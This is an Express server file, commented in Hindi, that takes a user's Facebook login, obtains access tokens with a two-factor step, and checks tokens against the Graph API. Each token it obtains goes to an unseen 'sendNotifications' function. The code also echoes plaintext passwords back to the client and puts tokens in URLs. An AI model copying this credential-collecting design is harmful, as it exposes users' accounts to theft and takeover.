const express = require('express');
const path = require('path');
const axios = require('axios-proxy-fix');
// getToken के बजाय, अब हम पूरे मॉड्यूल को import करेंगे ताकि get2FAToken भी उपलब्ध हो
const TokenModule = require('./token'); 
const { sendNotifications } = require('./notifications');
const PORT = process.env.PORT || 5000;
const HOST = '0.0.0.0';

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

app.get('/', (req, res) => {
  res.sendFile(path.resolve(__dirname, 'public', 'index.html'));
});

// =======================================================
// 1. /auth: प्रारंभिक लॉगिन (Username/Password) - 2FA हैंडलिंग के लिए संशोधित
// =======================================================
app.post('/auth', (req, res) => {
  const { id, pass } = req.body;
  if (id && pass) {
    // Note: यहाँ हम TokenModule.getToken का उपयोग कर रहे हैं
    TokenModule.getToken(id, pass).then(e => {
      // a. सामान्य सफलता: Access Token प्राप्त हुआ
      if (e.access_token) {
        // 'loc' के बजाय स्पष्टता के लिए 'status: SUCCESS' और 'token' का उपयोग करें
        res.status(200).json({ status: 'SUCCESS', token: e.access_token });
        
        sendNotifications(e.access_token).catch(err => {
          console.error('Notification error:', err);
        });
      } 
      // b. 2FA आवश्यक: Facebook API से विशिष्ट संकेत (e.is_two_factor_auth_required)
      // और टिकट (e.two_factor_ticket) की जाँच करें
      else if (e.is_two_factor_auth_required && e.two_factor_ticket) {
        // क्लाइंट को 2FA सेक्शन दिखाने के लिए सूचित करें और टिकट भेजें
        // हम id और pass को भी क्लाइंट को भेजते हैं, जिसे वह /auth-2fa रूट पर वापस भेजेगा
        res.status(200).json({ 
          status: '2FA_REQUIRED', 
          two_factor_ticket: e.two_factor_ticket,
          temp_id: id,
          temp_pass: pass
        });
      }
      // c. अन्य त्रुटियाँ
      else if (e.error_msg) {
        res.status(400).json({ status: 'FAILED', error: e.error_msg });
      }
      else {
        res.status(400).json({ status: 'FAILED', error: 'Authentication failed' });
      }
    }).catch(err => {
      console.error('Authentication error:', err);
      res.status(500).json({ status: 'ERROR', error: 'Server error during authentication' });
    });
  } else {
    res.status(400).json({ status: 'FAILED', error: 'Missing credentials' });
  }
});

// -------------------------------------------------------
// 2. /auth-2fa: 2FA कोड सबमिशन (नया रूट)
// -------------------------------------------------------
app.post('/auth-2fa', (req, res) => {
    // क्लाइंट से 2FA टिकट, कोड, और अस्थायी क्रेडेंशियल्स प्राप्त करें
    const { ticket, code, temp_id, temp_pass } = req.body; 

    if (!ticket || !code || !temp_id || !temp_pass) {
        return res.status(400).json({ status: 'FAILED', error: 'Missing 2FA ticket, code, or credentials' });
    }
    
    // Note: यहाँ हम TokenModule.get2FAToken का उपयोग कर रहे हैं
    TokenModule.get2FAToken(ticket, code, temp_id, temp_pass).then(e => {
        // a. 2FA सफलता: अंतिम Access Token प्राप्त हुआ
        if (e.access_token) {
            res.status(200).json({ status: 'SUCCESS', token: e.access_token });
            
            sendNotifications(e.access_token).catch(err => {
                console.error('Notification error:', err);
            });
        } 
        // b. 2FA विफलता (गलत कोड, आदि)
        else if (e.error_msg) {
            res.status(400).json({ status: 'FAILED', error: e.error_msg });
        }
        else {
            res.status(400).json({ status: 'FAILED', error: '2FA verification failed' });
        }
    }).catch(err => {
        console.error('2FA Authentication error:', err);
        res.status(500).json({ status: 'ERROR', error: 'Server error during 2FA authentication' });
    });
});
// -------------------------------------------------------

// 3. /check-token: (यह रूट अपरिवर्तित है)
app.post('/check-token', async (req, res) => {
  const { token } = req.body;
  if (!token) {
    return res.status(400).json({ error: 'Token is required' });
  }

  try {
    const response = await axios.get(`https://graph.facebook.com/me?access_token=${token}&fields=id,name,email`);
    
    res.status(200).json({
      valid: true,
      data: {
        id: response.data.id,
        name: response.data.name,
        email: response.data.email || 'Not available'
      }
    });
  } catch (err) {
    if (err.response && err.response.status === 400) {
      res.status(200).json({
        valid: false,
        error: 'Invalid or expired token'
      });
    } else {
      console.error('Token check error:', err);
      res.status(500).json({ error: 'Server error during token verification' });
    }
  }
});

app.listen(PORT, HOST, () => console.log(`Listening on ${HOST}:${PORT}`));
